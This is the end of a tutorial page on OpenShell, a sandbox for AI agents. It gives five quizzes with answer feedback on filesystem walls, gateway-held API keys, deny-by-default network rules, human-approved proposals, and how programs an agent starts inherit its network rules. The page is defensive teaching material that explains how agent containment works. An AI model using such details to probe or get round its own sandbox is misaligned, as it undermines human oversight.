  <div class="dx-cell"><h4>THE KEYS</h4><span class="dx-big">Never in the room</span>The gateway keeps the key. The agent holds a placeholder, swapped at the door only on calls to the bound host.</div>
  <div class="dx-cell"><h4>THE DOOR</h4><span class="dx-big">A person decides</span>A refused connection becomes a proposal with the prover's note. Approve, reject, or take an approval back.</div>
</div>

<!-- fold:break -->

Five questions to check that the three levers stick:

<div class="dx-island dx-quiz dx-reveal">
  <p class="dx-island-title">CHECK YOUR UNDERSTANDING</p>
  <p class="dx-quiz-q">Your agent is already running in its room when you realise it also needs to write to a new folder, /data. What do you do?</p>
  <button class="dx-quiz-opt" data-fb="Adding a path with policy set changes the saved policy, but the running agent keeps the walls it started with - and removing a path or changing the user is rejected outright.">Add /data to read_write and run policy set --wait</button>
  <button class="dx-quiz-opt" data-right data-fb="Right. Files, Landlock and the user are fixed at start. To change them you build a new room from the edited file; only network rules and providers change while it runs.">Delete the sandbox and create it again with /data in read_write</button>
  <button class="dx-quiz-opt" data-fb="Proposals only ever add network rules. A file refusal comes from the kernel: it writes no log line and draws no proposal - the only proof is the Permission denied the tool got back.">Wait for the refusal, then approve the proposal OpenShell drafts</button>
  <button class="dx-quiz-opt" data-fb="A provider carries a key and the network rule for its service. It has nothing to say about which folders the agent may touch.">Attach a provider that grants access to /data</button>
</div>

<div class="dx-island dx-quiz dx-reveal">
  <p class="dx-island-title">CHECK YOUR UNDERSTANDING</p>
  <p class="dx-quiz-q">You attach the search provider to a running sandbox, and the lab restarts the agent. What has changed for the agent?</p>
  <button class="dx-quiz-opt" data-fb="Nothing in OpenShell reads or judges what a request says. The protection is that the agent never held the real key in the first place.">OpenShell now scans its requests and strips out anything that looks like a key</button>
  <button class="dx-quiz-opt" data-fb="The real key never enters the room, encrypted or not. The gateway keeps it, and the swap happens outside the agent, at the door.">It receives the real key, encrypted so that only it can use it</button>
  <button class="dx-quiz-opt" data-right data-fb="Right. Inside the room TAVILY_API_KEY reads openshell:resolve:env:..., and the guard swaps in the real value just before a matching request to api.tavily.com leaves.">Its TAVILY_API_KEY is now a placeholder; the real key is added at the door, only on requests to api.tavily.com</button>
  <button class="dx-quiz-opt" data-fb="OpenShell never routes by what a request is about. Which service the agent uses is the operator's choice, made with providers and rules.">Searches on sensitive topics are now sent to a safer service</button>
</div>

<div class="dx-island dx-quiz dx-reveal">
  <p class="dx-island-title">CHECK YOUR UNDERSTANDING</p>
  <p class="dx-quiz-q">You reject the proposal for example.com. Ten minutes later, the agent tries example.com again. What happens?</p>
  <button class="dx-quiz-opt" data-right data-fb="Right. In OpenShell 0.1.12 a rejected place does not come back as a new proposal: the new try is only counted. The lab puts the card back so you know the agent asked again.">It is refused again, and the try is counted on the proposal you rejected - no new proposal appears</button>
  <button class="dx-quiz-opt" data-fb="Not in 0.1.12. A rejected place does not knock again as a fresh proposal. If you change your mind, write the rule yourself.">A fresh proposal is drafted, so you get to decide again</button>
  <button class="dx-quiz-opt" data-fb="A rejection adds no rule, and with no rule the answer is no. Deny by default does not wear off.">It goes through: a rejection only covered the one request it answered</button>
  <button class="dx-quiz-opt" data-fb="OpenShell restarts nothing for a refusal, an approval or a rejection. Network rules change while the agent runs; the agent simply gets a refused connection.">The agent is restarted so that it forgets about example.com</button>
</div>

<div class="dx-island dx-quiz dx-reveal">
  <p class="dx-island-title">CHECK YOUR UNDERSTANDING</p>
  <p class="dx-quiz-q">The weather rule names only /usr/local/bin/python3.12. Asked for a forecast, the agent's shell tool runs curl to send a GET to api.open-meteo.com. What happens?</p>
  <button class="dx-quiz-opt" data-fb="That is true only for a curl the agent did not start, such as one run with openshell sandbox exec. OpenShell checks the program or one of its ancestors, and this curl was started by the agent.">Refused: the rule names Python, not curl</button>
  <button class="dx-quiz-opt" data-fb="Proposals come only from connections no rule allows. This one matches the weather rule through an ancestor of curl: the agent itself.">Refused, and a proposal for curl waits at the door</button>
  <button class="dx-quiz-opt" data-fb="The request check applies to everything the rule covers. The rule is read-only, so a POST is refused - just like the upload the poisoned page asked for.">Let through - and a POST would be let through too, since curl is not checked</button>
  <button class="dx-quiz-opt" data-right data-fb="Right. OpenShell matches the program that connects or one of its ancestors, so what the agent starts shares the agent's rules. That is why a rule's method and path matter as much as its program.">Let through on the weather rule, because curl was started by the agent's Python</button>
</div>

<div class="dx-island dx-quiz dx-reveal">
  <p class="dx-island-title">CHECK YOUR UNDERSTANDING</p>
  <p class="dx-quiz-q">A proposal waits at the door: python3.12 wants to reach host.openshell.internal:8000. The prover's note says no new findings. What do you do?</p>
  <button class="dx-quiz-opt" data-fb="The prover looks for new reach for your keys and a few risky kinds of address. No key applies here, so it had nothing to report - which is not the same as safe.">Approve it: the prover found nothing risky</button>
  <button class="dx-quiz-opt" data-right data-fb="Right. Inside the room that name means your own machine, and a rule for it can reach services running there. The prover note is information, not a verdict.">Reject it: that name is your own machine, and the task does not need it</button>
  <button class="dx-quiz-opt" data-fb="Taking an approval back stops what comes next; it cannot undo what already went through while the rule stood. Approve only what the task needs.">Approve it now, and take it back later if anything looks wrong</button>
  <button class="dx-quiz-opt" data-fb="Being refused is the safe state. A refusal costs the agent one task; an approval for your own machine could cost you much more.">Approve it, because the agent is stuck until you do</button>
</div>

> Head to [Lab: Meet Your Agent](lab_meet_your_agent) to meet the agent you'll build this room around!
